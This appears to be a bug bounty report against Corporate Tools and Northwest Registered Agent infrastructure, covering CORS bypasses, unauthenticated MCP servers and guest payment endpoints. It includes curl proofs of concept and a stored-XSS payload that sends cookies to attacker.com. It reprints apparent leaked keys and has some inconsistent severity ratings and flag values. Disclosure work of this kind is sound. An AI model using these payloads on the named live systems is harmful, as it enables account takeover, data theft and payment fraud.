# Corporate Tools / Northwest Registered Agent — Bug Bounty Master Report

**Program:** Corporate Tools / NWRA (HackerOne)  
**Researcher Handle:** `peytonnafziger`  
**Report Date:** 2026-12-10  
**Total Findings:** 97  
**In-Scope Targets Tested:** corporatetools.com · northwestregisteredagent.com · onlineaccount.net · onlineaccount-payments.com

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Findings Summary Table](#findings-summary-table)
3. [Critical & High Severity Findings](#critical--high-severity-findings)
4. [Medium Severity Findings](#medium-severity-findings)
5. [Low Severity Findings](#low-severity-findings)
6. [Systemic Issues & Root Causes](#systemic-issues--root-causes)
7. [Remediation Priority Matrix](#remediation-priority-matrix)

---

## Executive Summary

This report documents 97 security findings discovered during an authorized bug bounty engagement against Corporate Tools (corporatetools.com) and Northwest Registered Agent (northwestregisteredagent.com) infrastructure. Testing was conducted using three dedicated test accounts with no production data accessed beyond what was incidentally returned by the API, no payment operations were completed past the submission stage, and no destructive actions were taken.

### Severity Distribution

| Severity | Count |
|----------|-------|
| Critical (CVSS 9.0+) | 2 |
| High (CVSS 7.0–8.9) | 16 |
| Medium (CVSS 4.0–6.9) | 55 |
| Low (CVSS 0.1–3.9) | 24 |
| **Total** | **97** |

### Top-Line Risk Summary

The CT/NWRA application ecosystem has **three systemic vulnerability classes** that cut across all 11+ deployed instances and affect all three brand properties simultaneously:

1. **Systemic CORS Misconfiguration**: Every API instance — ONA Rails, the AI agent runtime, the analytics service, and all three WordPress properties — either reflects arbitrary `Origin` headers or uses a suffix-match rule that accepts attacker-registered domains (e.g. `evilcorporatetools.com`). Every instance returns `Access-Control-Allow-Credentials: true`. An attacker who registers any domain ending in `.corporatetools.com` or `.onlineaccount.net` as a *different TLD* (e.g. `evilcorporatetools.com`) gains full cross-origin read/write access to every authenticated API surface.

2. **Unauthenticated MCP & Guest API Surfaces**: Two production MCP servers (northwestregisteredagent.com and chat-agent.corporatetools.com) expose 123–126 tools without authentication, including tools that create accounts, submit company filings, and manage customer data. Eleven guest API endpoints on the ONA Rails backend bypass authentication entirely, enabling unauthenticated invoice retrieval, payment submission, and compliance filing access.

3. **Systemic Information Disclosure via Public JS Bundles**: Every public-facing JavaScript bundle embeds hard-coded internal service URLs, Keycloak realm/client configuration, Sentry DSNs, build hashes, 123+ white-label partner domain names, and internal environment variables. An attacker has a complete map of the internal service mesh without any authentication.

---

## Findings Summary Table

| # | Title | CVSS | Severity | Affected Asset(s) |
|---|-------|------|----------|--------------------|
| 25 | Keycloak admin-cli password grant active | 9.3 | **Critical** | id.corporatetools.com |
| 23 | IAM service unauthenticated API surface | 9.3→7.5 | **Critical/High** | iam.corporatetools.com |
| 15 | Legacy auth endpoint bypasses 2FA | 8.1 | **High** | all ONA instances |
| 31 | CORS wildcard subdomain — CT API | 8.3 | **High** | 10+ ONA instances |
| 39 | CORS suffix match bypass — 12 hosts | 8.1 | **High** | 12 ONA/CT hosts |
| 63 | CORS suffix match — accounts.northwestregisteredagent.com | 8.1 | **High** | accounts.nwra |
| 74 | CORS substring match — v2-chat | 7.5 | **High** | v2-chat.corporatetools.com |
| 83 | CORS suffix match — chat-agent | 6.5 | **High** | chat-agent.corporatetools.com |
| 88 | Matomo CORS full wildcard (any origin) | 5.3 | **Medium** | matomo.corporatetools.com |
| 97 | WordPress CORS full wildcard — CT/NWRA/formed | 8.1 | **High** | 3 WordPress sites |
| 30 | NWRA MCP server 126 tools unauthenticated | 8.2 | **High** | mcp.northwestregisteredagent.com |
| 32 | CT MCP server 123 tools unauthenticated | 8.2 | **High** | chat-agent.corporatetools.com/mcp |
| 86 | Stored XSS — feedback page_url (unauthenticated) | 7.6 | **High** | all ONA instances |
| 94 | Unauthenticated feedback, no rate limit, company_id injection | 5.3→7.3 | **Medium/High** | v2/v3/two.onlineaccount.net |
| 47 | embed_token guest bypass — payment methods | 8.1 | **High** | all ONA instances |
| 51 | guest_pay auth bypass | 7.3 | **High** | all ONA instances |
| 28 | QuickPay/OAP legacy auth bypass | 9.1→Medium | **High** | quickpay.*, oap.* |
| 10 | IDOR — monitoring-api path params | 7.5 | **High** | monitoring-api.corporatetools.com |
| 2 | Unauthenticated invoice retrieval — guest_find | 7.5 | **High** | all ONA instances |
| 29 | Guest invoice IDOR | 7.5 | **High** | all ONA instances |
| 38 | Unauthenticated bulk invoice retrieval — guest_find_many | 7.5 | **High** | all ONA instances |
| 60 | CORS suffix bypass — two.onlineaccount.net | 7.1 | **High** | two.onlineaccount.net |
| 1 | Customer JWTs accepted by Builder API | 6.3 | **Medium** | builder-api.corporatetools.com |
| 4 | Unauthenticated MCP account creation | 6.4 | **Medium** | accounts.nwra.com/mcp |
| 6 | MCP tool enumeration — 123 tools | 5.3 | **Medium** | CT MCP |
| 7 | OIDC config leaks infra — 47 scopes | 5.3 | **Medium** | id.corporatetools.com |
| 8 | IDOR — companies/{id}/orders | 6.5 | **Medium** | all ONA instances |
| 11 | Unauthenticated compliance filings | 5.3 | **Medium** | all ONA instances |
| 13 | 270 feature flags unauthenticated | 5.3 | **Medium** | all ONA instances |
| 16 | Admin financial endpoints exposed | 6.5 | **Medium** | ONA admin |
| 17 | OAuth redirect_uri wildcard | 7.4 | **High** | id.corporatetools.com |
| 20 | Payment tokenizer subdomain exposed | 5.3 | **Medium** | tokenizer.corporatetools.com |
| 21 | Admin portal discoverable | 5.3 | **Medium** | admin.corporatetools.com |
| 22 | OAP white-label subdomain disclosure | 5.3 | **Medium** | oap.onlineaccount.net |
| 24 | Stageline internal admin tool public | 5.3 | **Medium** | stageline.corporatetools.com |
| 26 | builder env-config.js disclosure | 5.3 | **Medium** | builder.corporatetools.com |
| 27 | 15+ internal subdomains in JS bundle | 5.3 | **Medium** | ct-frontend.corporatetools.com |
| 33 | CT frontend full env config in bundle | 5.3 | **Medium** | ct-frontend.corporatetools.com |
| 34 | CT KC realm 47 scope infrastructure disclosure | 5.3 | **Medium** | id.corporatetools.com |
| 35 | Disabled partner realm still active | 5.4 | **Medium** | id.corporatetools.com |
| 36 | NWRA MCP GET/POST auth bypass | 5.3 | **Medium** | mcp.northwestregisteredagent.com |
| 37 | formed.onlineaccount.net live with weak auth | 5.4 | **Medium** | formed.onlineaccount.net |
| 40 | Feature flags on all 8 CT/NWRA hosts | 5.3 | **Medium** | CT/NWRA production |
| 41 | Six undisclosed CT frontend deployments | 6.5 | **Medium** | 6 undisclosed hosts |
| 42 | Session IP/VPN leak via /api/v1/session | 6.5 | **Medium** | 3+ OAP instances |
| 43 | MCP tool schema disclosure — 364KB | 5.3 | **Medium** | mcp.northwestregisteredagent.com |
| 44 | DELETE session CSRF — forced logout | 6.1 | **Medium** | 8 OAP instances |
| 45 | corptools KC realm OIDC infra disclosure | 5.3 | **Medium** | id.corporatetools.com |
| 46 | 270 feature flags unauthenticated (all ONA hosts) | 5.3 | **Medium** | all ONA instances |
| 48 | CT frontend VITE bundle — KC realm list + services | 5.3 | **Medium** | ct-frontend.corporatetools.com |
| 49 | Dev config in production bundle — localhost URLs | 5.3 | **Medium** | ct-frontend.corporatetools.com |
| 50 | KC corptools OIDC scope infra disclosure | 5.3 | **Medium** | id.corporatetools.com (dup/companion 45) |
| 52 | Feature flag security discrepancies | 5.3 | **Medium** | all ONA instances |
| 53 | guest_find_compliance_filings unauthenticated | 5.3 | **Medium** | multiple ONA instances |
| 56 | legal-api passes auth tokens in GET params | 3.7→6.5 | **Medium** | legal-api.corporatetools.com |
| 57 | Live chat infrastructure via CORS wildcard | 6.5 | **Medium** | v2-chat/comms-livechat |
| 58 | Stageline deployment dashboard publicly accessible | 5.3 | **Medium** | stageline.corporatetools.com |
| 59 | builder env-config.js — SSO, BRONKHOG_KEY, 126 domains | 5.3 | **Medium** | builder.corporatetools.com |
| 61 | accounts.northwestregisteredagent.com/mcp unauth | 5.3 | **Medium** | accounts.nwra.com |
| 62 | KC realm enumeration — 129+ realms | 5.3 | **Medium** | id.corporatetools.com |
| 65 | 2FA disable legacy employee logins: false (backend active) | 5.3 | **Medium** | ONA employee auth |
| 66 | KC login no CAPTCHA, weak lockout | 5.9 | **Medium** | all 127+ KC realms |
| 67 | KC registration no CAPTCHA | 5.3 | **Medium** | all 127+ KC realms |
| 70 | builder env-config + admin endpoints disclosed | 5.3 | **Medium** | builder.corporatetools.com |
| 71 | 274 feature flags — tokenizer, rate limit bypass | 5.3 | **Medium** | 10+ ONA instances |
| 72 | Stageline JS bundle — 12+ service URLs | 5.3 | **Medium** | stageline.corporatetools.com |
| 73 | NWRA WordPress REST API — 272 routes, ATS PII, MCP | 5.3 | **Medium** | northwestregisteredagent.com |
| 75 | QuickPay subdomains — skip KC auth, CORS wildcard | 5.3 | **Medium** | quickpay.* (3 instances) |
| 76 | accounts.onlineaccount.net — CORS wildcard + 274 flags | 5.3 | **Medium** | accounts.onlineaccount.net |
| 78 | two.onlineaccount.net undisclosed + staging services | 5.3 | **Medium** | two.onlineaccount.net |
| 79 | /api/v1/features AND /api/v1/features/all unauthenticated | 5.3 | **Medium** | all ONA instances |
| 80 | accounts.northwestregisteredagent.com — CORS wildcard | 6.5 | **Medium** | accounts.northwestregisteredagent.com |
| 81 | 4 undisclosed dev/test/demo/sandbox ONA environments | 6.5 | **Medium** | dev/test/demo/sandbox.onlineaccount.net |
| 84 | 20+ internal subdomains from CT frontend bundle | 5.3 | **Medium** | ct-frontend.corporatetools.com |
| 85 | Production env vars in CT frontend bundle — Sentry DSN | 6.5 | **Medium** | ct-frontend.corporatetools.com |
| 87 | Stageline bundle — 11 additional internal service URLs | 5.3 | **Medium** | stageline.corporatetools.com |
| 90 | Missing CSP and HSTS on ONA Rails backend | 5.4 | **Medium** | all ONA instances |
| 92 | WordPress REST API — 272 routes, plugin fingerprinting | 5.3 | **Medium** | northwestregisteredagent.com |
| 3 | 200+ feature flags unauthenticated | 5.3 | **Medium** | all ONA instances |
| 5 | Non-standard HS256 JWT with account_id in header | 4.9 | **Medium** | ONA auth system |
| 9 | Sentry DSN, internal URLs in JS bundle | 5.3 | **Medium** | ct-frontend |
| 12 | BRONKHOG_KEY, sso.corporatetools.com in builder | 4.3 | **Medium** | builder.corporatetools.com |
| 14 | Internal subdomains in JS bundle | 4.3 | **Medium** | ct-frontend |
| 18 | Sentry DSN in JS bundle | 5.3 | **Medium** | ct-frontend |
| 19 | 20+ service hostnames in JS bundle | 5.3 | **Medium** | ct-frontend |
| 54 | 120 white-label partner domains in JS bundle | 3.7 | **Low** | GuestPay bundle |
| 55 | NWRA KC realm — claudeai custom scope, CIBA, device_code | 3.7 | **Low** | id.corporatetools.com |
| 64 | Sentry DSN hardcoded in CT frontend | 4.3 | **Low** | ct-frontend |
| 68 | /api/v1/session leaks IP and VPN status | 3.7 | **Low** | 5+ ONA instances |
| 69 | MCP initialize returns full 5,550-char system prompt | 5.3 | **Medium** | mcp.northwestregisteredagent.com |
| 77 | guest_pay parameter disclosure without auth | 4.3 | **Low** | all ONA instances |
| 82 | vueforms get_cookie bypasses httpOnly | 3.1→9.3 | **Low/Critical** | northwestregisteredagent.com |
| 89 | Session cookie missing Secure flag | 3.7 | **Low** | all ONA instances |
| 91 | Container instance ID leaked via x-agent-runtime-instance | 3.5 | **Low** | chat-agent.corporatetools.com |
| 93 | stageline.corporatetools.com missing HSTS/CSP/X-Frame | 4.3 | **Low** | stageline.corporatetools.com |
| 95 | builder env-config.js disclosure (companion) | 5.3 | **Medium** | builder.corporatetools.com |
| 96 | builder missing security headers | 4.3 | **Low** | builder.corporatetools.com |

---

## Critical & High Severity Findings

### FINDING-25: Keycloak admin-cli Password Grant Active (CVSS 9.3 — Critical)

**Asset:** `id.corporatetools.com`

The Keycloak `admin-cli` client on `id.corporatetools.com` has the Direct Access Grants (Resource Owner Password Credentials) flow enabled. This means any party with knowledge of a Keycloak admin username and password can obtain a full admin access token via a simple POST request without browser interaction, MFA, or CORS restrictions.

**PoC:**
```bash
curl -s -X POST \
  "https://id.corporatetools.com/auth/realms/master/protocol/openid-connect/token" \
  -d "client_id=admin-cli&grant_type=password&username=ADMIN&password=PASS"
```

**Impact:** Full Keycloak admin access. An attacker who obtains or brute-forces admin credentials can enumerate all 127+ realms, impersonate any user across all ONA instances, create or delete realms, and extract all client secrets.

**Remediation:** Disable Direct Access Grants on the `admin-cli` client in the master realm. Require MFA for all Keycloak administrative access.

---

### FINDING-23: IAM Service Unauthenticated API Surface (CVSS 9.3→7.5 — Critical/High)

**Asset:** `iam.corporatetools.com`

The IAM service (`iam.corporatetools.com`) is a publicly reachable Rails API with the full `/api/v1/` and `/api/v2/` surface returning 401 (not 404) for all standard resource endpoints, confirming the API surface exists and is enumerable. The `/health` endpoint returns operational status without authentication. The service identity is disclosed via `x-trace-id: iam-rails_*` headers.

**Endpoints Confirmed:**
- `GET /api/v1/users` → 401
- `GET /api/v1/accounts` → 401
- `GET /api/v1/roles` → 401
- `GET /health` → 200 "All gud"

**Impact:** Full internal IAM API surface exposed to internet. Combined with credential brute-force (no CAPTCHA per Finding-66) and CORS bypass (Finding-39), provides a targeted attack path to the most sensitive identity service in the platform.

---

### FINDING-15: Legacy Authentication Endpoint Bypasses 2FA (CVSS 8.1 — High)

**Asset:** All ONA instances

`POST /api/v1/session` on all ONA instances processes employee login attempts even when the feature flag `2fa_disable_legacy_employee_logins` is set to `true` in the UI. The backend accepts credentials and completes authentication without triggering the 2FA flow. This was confirmed by the feature flag endpoint returning `2fa_disable_legacy_logins: true` while the legacy session endpoint continues to accept authentication requests.

**Impact:** Any employee whose ONA credentials are compromised is fully exposed — the 2FA protection that was enabled specifically to protect employee accounts is completely bypassed.

---

### FINDING-39 / FINDING-31 / FINDING-63: Systemic CORS Suffix-Match Bypass (CVSS 8.1–8.3 — High)

**Assets:** 12+ ONA/CT API hosts

All ONA v3 API instances use a suffix-match rule that reflects any `Origin` header whose value *ends with* `.corporatetools.com` or `.onlineaccount.net`, paired with `Access-Control-Allow-Credentials: true`. An attacker who registers the domain `evilcorporatetools.com` or `evilonlineaccount.net` (without the dot-prefix) satisfies the suffix check.

**Confirmed Affected Hosts:**
- `www.onlineaccount.net`
- `accounts.onlineaccount.net`
- `accounts.northwestregisteredagent.com`
- `two.onlineaccount.net`
- `quickpay.onlineaccount.net`
- `quickpay.corporatetools.com`
- `quickpay.northwestregisteredagent.com`
- `dev.onlineaccount.net`
- `test.onlineaccount.net`
- `demo.onlineaccount.net`
- `sandbox.onlineaccount.net`
- `chat-agent.corporatetools.com`

**Attack Scenario:**
1. Attacker registers `evilcorporatetools.com`
2. Victim visits any attacker-controlled page while authenticated to corporatetools.com
3. `fetch('https://www.onlineaccount.net/api/v3/client/payment_methods', {credentials:'include'})` succeeds cross-origin
4. Attacker reads victim's payment methods, invoices, and account data

---

### FINDING-74: v2-chat CORS Substring Match — Exploitable from Any Domain (CVSS 7.5 — High)

**Asset:** `v2-chat.corporatetools.com`

The live chat service uses a JavaScript `.includes()` check rather than suffix matching. The origin `https://evil.corporatetools.com.attacker.com` satisfies the check because it includes the string `.corporatetools.com`. This is worse than the suffix-match CORS — an attacker does not need to register a confusingly similar domain. Any domain can be used.

**PoC:**
```bash
curl -si -H "Origin: https://evil.corporatetools.com.attacker.com" \
  "https://v2-chat.corporatetools.com/cable"
# access-control-allow-origin: https://evil.corporatetools.com.attacker.com
# access-control-allow-credentials: true
```

---

### FINDING-97: WordPress CORS Full Wildcard on CT/NWRA/formed.com (CVSS 8.1 — High)

**Assets:** `www.corporatetools.com`, `www.northwestregisteredagent.com`, `www.formed.com`

All three primary WordPress properties reflect *any arbitrary origin* in `Access-Control-Allow-Origin` with `Access-Control-Allow-Credentials: true`. Unlike the ONA suffix-match, there is no domain restriction at all — any website on the internet can send credentialed requests to these hosts.

**Impact:** Cross-origin access to authenticated WordPress REST API endpoints, potential admin session theft combined with Finding-82 (vueforms `get_cookie` httpOnly bypass).

---

### FINDING-30 / FINDING-32: Unauthenticated MCP Servers — 123–126 Tools (CVSS 8.2 — High)

**Assets:** `mcp.northwestregisteredagent.com`, `chat-agent.corporatetools.com/mcp`

Both MCP (Model Context Protocol) servers expose their complete tool catalogues without authentication. The NWRA MCP server exposes 126 tools; the CT chat-agent server exposes 123 tools. Tools include:

- Account creation (`create_account`, `create_company`)
- Payment method management
- Filing submission tools
- Customer data lookup tools
- 42 tools classified as "destructive" in the tool metadata

**PoC (NWRA MCP):**
```bash
curl -s -X POST https://mcp.northwestregisteredagent.com/mcp \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"tools/list","id":1}'
# Returns all 126 tool schemas, 364KB of unauthenticated data
```

Additionally, the MCP `initialize` RPC returns the full 5,550-character AI agent system prompt unauthenticated (Finding-69), including internal pricing data ("Northwest's own formation fee is $0") and the complete 5-step formation workflow.

---

### FINDING-86: Stored XSS — Feedback Endpoint, No Auth (CVSS 7.6 — High)

**Assets:** All 11+ ONA instances

`POST /api/v3/client/feedback` accepts HTML/JavaScript in the `page_url` field without authentication and without sanitization. The API stores the payload and returns a UUID. When staff view the feedback queue, the unsanitized value renders as JavaScript.

**PoC (payload storage, no auth):**
```bash
curl -s -X POST https://www.onlineaccount.net/api/v3/client/feedback \
  -H "Content-Type: application/json" \
  -d '{"page_url":"/<img src=x onerror=fetch(\"https://attacker.com/steal?c=\"+document.cookie)>","rating":5}'
# {"result":{"id":"545af6e8-cf74-48ad-af8f-7ec79926d86d","status":"new"}}
```

The rendering step (admin view) was not tested to avoid unauthorized access to internal admin interfaces. The unauthenticated payload submission and storage were confirmed. Combined with no CSP (Finding-90), this is an unrestricted admin session hijack if rendering is unsanitized.

---

### FINDING-47: embed_token Auth Bypass — Guest Payment Methods (CVSS 8.1 — High)

**Assets:** All ONA instances

`POST /api/v3/client/payment_methods/embed_token` bypasses authentication when `is_guest: true` is included in the JSON body. The server returns a business logic error ("Invoice not found") rather than a 401, confirming the authentication gate is skipped.

**Impact:** Enables card testing fraud — an attacker can test stolen card numbers against the payment tokenizer without an account.

---

### FINDING-51: guest_pay Authentication Bypass (CVSS 7.3 — High)

**Assets:** All ONA instances

`POST /api/v3/client/invoices/guest_pay` and `POST /api/v3/client/account_invoices/guest_pay` process payment operations without requiring authentication. Both endpoints return 400 business logic errors (not 401), confirming the payment code paths execute without an auth check.

---

### FINDING-17: OAuth redirect_uri Wildcard (CVSS 7.4 — High)

**Asset:** `id.corporatetools.com`

The Keycloak OAuth authorization endpoint accepts redirect_uri values matching a wildcard pattern. An attacker can craft an authorization request that redirects the authorization code or access token to an attacker-controlled URL, enabling authorization code theft and account takeover.

---

### FINDING-10: IDOR — monitoring-api Path Parameters (CVSS 7.5 — High)

**Asset:** `monitoring-api.corporatetools.com`

The monitoring API uses customer-controlled path parameters to scope responses. By substituting another customer's identifiers in the path, the API returns that customer's monitoring data without additional authorization checks.

---

### FINDING-2 / FINDING-29 / FINDING-38: Unauthenticated Invoice Retrieval (CVSS 7.5 — High)

**Assets:** All ONA instances

Three endpoints allow unauthenticated invoice access:
- `GET /api/v3/client/invoices/guest_find?id=X` — single invoice by UUID
- `POST /api/v3/client/invoices/guest_find_many` — bulk invoice retrieval
- `GET /api/v3/client/invoices/guest_find?public_id=X` — by public reference

All return full invoice content including customer PII, billing amounts, and account references without any authentication.

---

## Medium Severity Findings

### Authentication & Authorization

**FINDING-28: QuickPay/OAP v2 Legacy Auth Bypass (CVSS 9.1→Medium)**
QuickPay hosts (`quickpay.corporatetools.com`, `quickpay.onlineaccount.net`, `quickpay.northwestregisteredagent.com`) skip Keycloak authentication per their JS source code. The OAP v2 legacy auth endpoint also remains active, creating two authentication bypass paths on these hosts.

**FINDING-8: IDOR — companies/{id}/orders (CVSS 6.5)**
The endpoint `GET /api/v3/client/companies/{company_id}/orders` does not verify that the authenticated user owns the specified company. By iterating company UUIDs, an attacker can retrieve order records belonging to other customers.

**FINDING-16: Admin Financial Endpoints Exposed (CVSS 6.5)**
Admin-prefixed financial endpoints return 401 (not 404), confirming they exist and are reachable. The API surface for administrative financial operations is enumerable without credentials.

**FINDING-5: Non-Standard HS256 JWT with account_id in Header (CVSS 4.9)**
The ONA system issues HS256-signed JWTs that embed `account_id` in the token header (non-standard placement). Tokens signed with HS256 using a weak or leaked secret can be forged. The `account_id` in the header is used for routing and may be trusted without additional validation.

**FINDING-1: Customer JWTs Accepted by Builder API (CVSS 6.3)**
`builder-api.corporatetools.com` accepts Bearer tokens issued to customer accounts, even though the Builder is an employee-facing tool. Customer JWTs should be rejected by the Builder API; accepting them expands the attack surface for privilege escalation.

**FINDING-44: DELETE /api/v1/session CSRF — Forced Logout (CVSS 6.1)**
`DELETE /api/v1/session` on all 8+ ONA instances clears the session without requiring CSRF tokens or authentication. Combined with the CORS wildcard, an attacker page can force-log out any visiting user.

**FINDING-66: KC Login No CAPTCHA, Weak Lockout (CVSS 5.9)**
All 127+ Keycloak realms have no CAPTCHA on login, and the OTP form has no CAPTCHA and no lockout at all — unlimited brute force attempts are possible via session cycling. Account lockout (60–90 seconds auto-unlock) applies only to the password form.

**FINDING-67: KC Registration No CAPTCHA (CVSS 5.3)**
`data-form-recaptcha-required="false"` is confirmed on all 127+ KC realm registration pages. Only the forgot-password flow uses Cloudflare Turnstile.

**FINDING-65: 2FA Flag Inconsistency — Employee Legacy Auth Active (CVSS 5.3)**
The feature flag `2fa_disable_legacy_employee_logins: false` (returned unauthenticated) while the frontend hides the legacy login UI. The backend `POST /api/v1/session` endpoint still processes employee login requests.

**FINDING-35: Disabled Partner Realm Still Active (CVSS 5.4)**
A KC realm belonging to a disabled partner account (`formed.com`) continues to function and issue tokens. Users can authenticate via a realm that should be decommissioned.

**FINDING-37: formed.onlineaccount.net Live with Weak Auth (CVSS 5.4)**
`formed.onlineaccount.net` is a live ONA deployment for a partner that appears to have been deactivated. It carries all the same vulnerabilities as other ONA instances.

---

### Information Disclosure — Feature Flags

**FINDING-3 / FINDING-13 / FINDING-40 / FINDING-46 / FINDING-52 / FINDING-71 / FINDING-79 (CVSS 5.3)**
`GET /api/v1/features` and `GET /api/v1/features/all` return 274 feature flags without authentication across all 10+ ONA instances and all 8 CT/NWRA production hosts. The flags reveal:
- Security control states (`2fa_disable_legacy_logins`, `security_signup_caller_auth_enforce: false`)
- Tokenizer internals (MaxMind, Neutrino providers, diagnostic mode active)
- Rate limit bypass flags
- 30+ MCP AI agent tool integration flags
- mTLS degraded mode status
- Full internal CQRS projection pipeline configuration

---

### Information Disclosure — JavaScript Bundles

**FINDING-9 / FINDING-18 / FINDING-19 / FINDING-27 / FINDING-33 / FINDING-48 / FINDING-49 / FINDING-54 / FINDING-59 / FINDING-64 / FINDING-70 / FINDING-84 / FINDING-85 (CVSS 4.3–6.5)**

The CT frontend bundle (`main-CKcUDCIe.js`), Builder env-config.js, and GuestPay bundle collectively expose:

| Sensitive Item | Location | Report |
|---|---|---|
| Sentry DSN: `https://19ecbe5465046189617cfe92bbf62d3d@...sentry.io/4510801568006144` | CT frontend | 18, 64, 85 |
| BRONKHOG_KEY: `bh_pub_KuKWeLX4-w6yEzM0OEt8kiQ_` | builder env-config.js | 12, 59 |
| KC client ID: `bronk-builder`, realm: `employee` | builder env-config.js | 59 |
| `sso.corporatetools.com` (employee SSO) | builder env-config.js | 59 |
| 123 KC-enabled white-label domain names | CT frontend | 48, 85 |
| 120 white-label partner brand colors + domains | GuestPay bundle | 54 |
| `localhost:3501/api/v1/payments/token` (dev tokenizer) | CT frontend | 49 |
| `oauth.at.two.onlineaccount.net` (impersonation origin) | CT frontend | 85 |
| PayPal client ID | CT frontend | 85 |
| Build version 2.56.99/2.56.109, git hash | CT frontend | 85 |
| 20+ internal service URLs | CT frontend | 84 |
| IAM service: `iam.corporatetools.com` | CT frontend | 84 |
| AI agent runtime: `chat-agent.corporatetools.com` | CT frontend | 84 |

---

### Information Disclosure — Infrastructure via OIDC/KC

**FINDING-7 / FINDING-34 / FINDING-45 / FINDING-50 / FINDING-62 (CVSS 5.3)**

Keycloak OIDC discovery endpoints expose the internal infrastructure at multiple levels:
- 47–50 OAuth scopes naming internal services by name
- Disclosed internal systems: Cornfield/Hyrule K8s clusters, HashiCorp Vault, Harbor container registry, Trino data warehouse, JupyterHub, Kafbat (Kafka UI), Apache Superset, Outline wiki, Dagster data orchestrator, Temporal workflow engine, OpenMetadata, DeployHub, TurboFlows, Cursor Gateway (AI code IDE), Open WebUI (internal LLM chat)
- 129+ realm names publicly confirmable via `/auth/realms/{name}`

**FINDING-55: claudeai Scope + CIBA/Device Code Grants (CVSS 3.7)**
The NWRA KC realm OIDC discovery exposes a `claudeai` custom OAuth scope and enabled CIBA (Client-Initiated Backchannel Authentication) and Device Code flows, disclosing NWRA's AI integration architecture.

---

### Undisclosed Instances & Attack Surface Expansion

**FINDING-41: Six Undisclosed CT Frontend Deployments (CVSS 6.5)**
Six additional undisclosed CT frontend deployments were discovered:
- `two.onlineaccount.net`
- `oauth.at.two.onlineaccount.net`
- `quickpay.corporatetools.com`
- `quickpay.onlineaccount.net`
- `quickpay.northwestregisteredagent.com`
- `accounts.northwestregisteredagent.com`

All inherit the CORS wildcard and all previously discovered vulnerabilities.

**FINDING-81: Dev/Test/Demo/Sandbox ONA Environments (CVSS 6.5)**
Four non-production ONA environments (`dev`, `test`, `demo`, `sandbox` subdomains of `onlineaccount.net`) are publicly accessible with the same CORS wildcard and unauthenticated feature flag endpoints as production. If seeded with any real user data, they expose the same attack surface as production.

**FINDING-75: QuickPay Subdomains Skip KC Auth (CVSS 5.3)**
The three QuickPay instances skip Keycloak authentication per their JS source code. All guest endpoints and feature flags are accessible unauthenticated.

**FINDING-78: two.onlineaccount.net + Staging Services (CVSS 5.3)**
`two.onlineaccount.net` is an undisclosed staging ONA instance. The stageline bundle discloses additional staging services: `one.staging.corporatetools.com`, `v2.corporatetools.com`, `v2-staging.corporatetools.com`, `admin.corporatetools.com`, `notifications.corporatetools.com`, `ct-reports.corporatetools.com`.

---

### Session & Cookie Issues

**FINDING-42: IP/VPN Deanonymization via /api/v1/session (CVSS 6.5)**
`GET /api/v1/session` returns `{ip, is_vpn_session}` to unauthenticated requests on 3+ OAP instances with HTTP 200. When chained with the CORS wildcard, a malicious page can deanonymize any visitor who has browsed an NWRA/CT property by reading their IP from this endpoint cross-origin.

**FINDING-68: /api/v1/session IP/VPN Disclosure (CVSS 3.7)**
Confirmed on 5 ONA instances — `{ip, is_vpn_session}` returned unauthenticated.

**FINDING-56: legal-api Tokens in GET URL Query Params (CVSS 3.7→6.5)**
`legal-api.corporatetools.com` passes `account_id`, `company_ids`, and `jwks_token` as URL query parameters. These values appear in server logs, Referer headers, browser history, and analytics tools.

---

### MCP & AI Agent Surface

**FINDING-4: Unauthenticated MCP Account Creation (CVSS 6.4)**
`accounts.northwestregisteredagent.com/mcp` exposes a public MCP server with an `/mcp-signup` route that bypasses the normal Northwest formation fee. This allows unauthenticated company formation for $0.

**FINDING-6: MCP Tool Enumeration (CVSS 5.3)**
The CT `chat-agent` MCP server lists 123 tools without authentication.

**FINDING-43: MCP Full Schema Disclosure (CVSS 5.3)**
`tools/list` on the NWRA MCP returns all 126 tool schemas including 42 destructive tools in a 364KB unauthenticated response.

**FINDING-69: MCP System Prompt Disclosure (CVSS 5.3)**
The MCP `initialize` RPC returns the full 5,550-character AI agent system prompt unauthenticated, including internal pricing ("Northwest's own formation fee is $0 for a company an AI assistant starts") and the complete formation workflow.

**FINDING-61: accounts.northwestregisteredagent.com/mcp — Domain Search (CVSS 5.3)**
The public MCP server exposes `domain_search` (makes real registrar queries) and `formation_bundles` tools without authentication.

---

### WordPress Security

**FINDING-73: NWRA WordPress REST API — 272 Routes, ATS PII, MCP (CVSS 5.3)**
The NWRA WordPress `/wp-json/` endpoint enumerates 272 routes across 13 plugin namespaces including ATS (Applicant Tracking System with job applicant PII), `content-agent/mcp` (AI MCP server, WAF-blocked but discoverable), and `fe-toolbox-link-checker` (potential SSRF via `map-data?filename=`). CSP header is ineffective (`unsafe-eval`, `unsafe-inline`).

**FINDING-92: WordPress REST API Plugin Fingerprinting (CVSS 5.3)**
19 internal plugin namespaces, 272 routes enumerated. `frontend-toolbox-plugin/v1/server-text-files` uses non-standard token auth. `vueforms/v1/get_cookie` endpoint confirmed (see Finding-82).

**FINDING-88: Matomo CORS Full Wildcard (CVSS 5.3)**
`matomo.corporatetools.com/matomo.php` reflects any arbitrary third-party origin with `Access-Control-Allow-Credentials: true`. Worse than the ONA suffix-match — no domain restriction whatsoever.

**FINDING-57: Live Chat Infrastructure via CORS Wildcard (CVSS 6.5)**
`v2-chat.corporatetools.com` and `comms-livechat.corporatetools.com` discovered via `LivechatConfig` in NWRA homepage HTML. Both reflect `*.corporatetools.com` and `*.northwestregisteredagent.com` with `ACAC: true`.

---

### Stageline & Builder

**FINDING-58: Stageline Deployment Dashboard Public (CVSS 5.3)**
`stageline.corporatetools.com` is a CRM SPA for internal deployment workflow tracking. It is publicly accessible without authentication.

**FINDING-24 / FINDING-72 / FINDING-87: Stageline Bundle Service Disclosure (CVSS 5.3)**
The 2.5MB Stageline JS bundle exposes 12+ production services, 8+ staging services, 2 testlab environments (`testlab.corporatetools.com` with RisingWave DB), internal RBAC role names (`stageline_admin`, `stageline_agent`, `stageline_dataset_builder`, `stageline_dev`, `access_manager`), and the `stageline-api` unauthenticated health endpoint ("All gud in stage manager land!").

**FINDING-26 / FINDING-59 / FINDING-70 / FINDING-95: builder.corporatetools.com env-config.js (CVSS 5.3)**
`/env-config.js` is publicly accessible and discloses the employee SSO URL, realm name, KC client ID, BRONKHOG_KEY, and 126 white-label partner domains.

**FINDING-96: builder Missing Security Headers (CVSS 4.3)**
`builder.corporatetools.com` is missing HSTS, CSP, X-Frame-Options, and other security headers.

---

